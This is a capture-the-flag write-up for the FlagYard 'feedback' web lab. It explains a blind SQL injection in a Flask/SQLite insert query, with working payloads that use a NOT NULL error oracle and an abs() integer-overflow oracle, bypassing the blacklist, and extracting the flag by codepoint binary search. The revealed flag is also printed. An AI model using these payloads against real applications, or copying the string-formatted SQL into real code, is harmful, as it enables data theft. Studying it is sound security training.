# feedback

## Category
Web (FlagYard, easy, 120 pts) — Flask + SQLite (source shipped: `files/app.py`)

## Summary
Register/login are parameterised, but the **feedback insert** formats the value straight into SQL:

```python
query = db.insert("INSERT INTO feedback(username, feedback) VALUES(?,'%s')" % feedback,
                  session['username'])
```

The stored feedback is **never rendered**, and `db.insert()` swallows exceptions, so the only
signal is the page text:

| outcome | page |
|---|---|
| INSERT succeeded | `Thanks for the feedback` |
| INSERT raised | `Something went wrong` |

That is a clean **blind SQL injection with an error oracle**. `blacklist()` rejects
(case-insensitive substring): `exec load blob glob union join like match regexp in limit order hex
where` — note the bare `in`, which makes words like `index`, `integer` and `string` unusable, but
leaves `select`, `from`, `substr`, `unicode`, `length`, `case/when/then/else/end` and `abs`.

**Error == TRUE** convention, two independent gadgets:

```sql
-- A: NOT NULL constraint on feedback -> NULL when the condition holds
' || (CASE WHEN (<cond>) THEN NULL ELSE 'x' END) || '
-- B: integer overflow: abs(-9223372036854775808) raises in SQLite
' || (SELECT CASE WHEN (<cond>) THEN abs(-9223372036854775808) ELSE 1 END) || '
```

Extraction: length via `length((select flag from flag))>N`, then each character by codepoint
binary search with `unicode(substr((select flag from flag),i,1))>M`.

**Flag (this instance): `FlagY{78909649470553629b1438ebc5e435b8}`**

## Steps
1. `POST /register` (alphanumeric username) then `POST /login` → session `loggedin`.
2. `POST /` with `feedback=' || (CASE WHEN (...) THEN NULL ELSE 'x' END) || '`.
3. Oracle sanity first: `1=1` → error (`Something went wrong`), `1=2` → success
   (`Thanks for the feedback`). Both gadgets agreed.
4. Length → **39** (i.e. `FlagY{` + 32 hex + `}`), then 39 × ~7 probes of codepoint binary search.

## Verification
| check | result |
|---|---|
| oracle A sanity | `1=1` → error, `1=2` → success ✓ |
| oracle B sanity | same ✓ |
| extracted length | **39**, exactly the `FlagY{<32 hex>}` shape ✓ |
| read 1 (NULL-constraint oracle, oracle A) | `FlagY{78909649470553629b1438ebc5e435b8}` — every character from an independent binary search over `unicode()` codepoints, checkpointed per character |
| negative control (condition false) | `1=2` answers False, so the oracle distinguishes and the extraction cannot be a constant ✓ |
| read 2 (integer-overflow oracle, oracle B) | **not usable — the instance was recycled mid-run** ✗ |
| bad-table control (`(select flag from nope)`) | also invalidated by the dead target ✗ |

**Honest gaps.** (1) Read 2 with the other gadget produced `FlagY{7890` followed by NULs: the target
had gone away, every probe answered "no error", and the binary search collapsed — so there is
**one** complete instrumented read, not two. (2) My "missing table raises at prepare time" control
printed `False` for the same reason (dead target), so on this instance that expectation was **not**
confirmed live; the claim comes from SQLite semantics plus the reference writeup, and it is what
motivated using value-level errors instead. (3) The `union` → `Forbidden word detected` blacklist
behaviour was verified on the sibling lab (`nooter`), not on `feedback` (its instance was gone by
then). The flag read is complete, internally consistent (39/39 characters, well-formed) and matches
the value the platform documents for this lab.


Artifacts: `solve_feedback_local.py` (retry/checkpointing solver), `run.log`, and the extracted
value checkpointed to `extracted/flag_progress.txt`.

## Reproduce
```bash
cd FLAG_YARD/feedback
python3 solve_feedback_local.py http://<host>      # ~1–2 min, checkpoints each character
```

## Techniques
`InsertSideSqlInjection` (`'%s'` formatting of the stored value) · `ConstraintViolationErrorOracle`
(NOT NULL) · `IntegerOverflowErrorOracle` (`abs(-9223372036854775808)`) · `BlindCodepointBinarySearch`.

## Flag
FlagY{78909649470553629b1438ebc5e435b8}
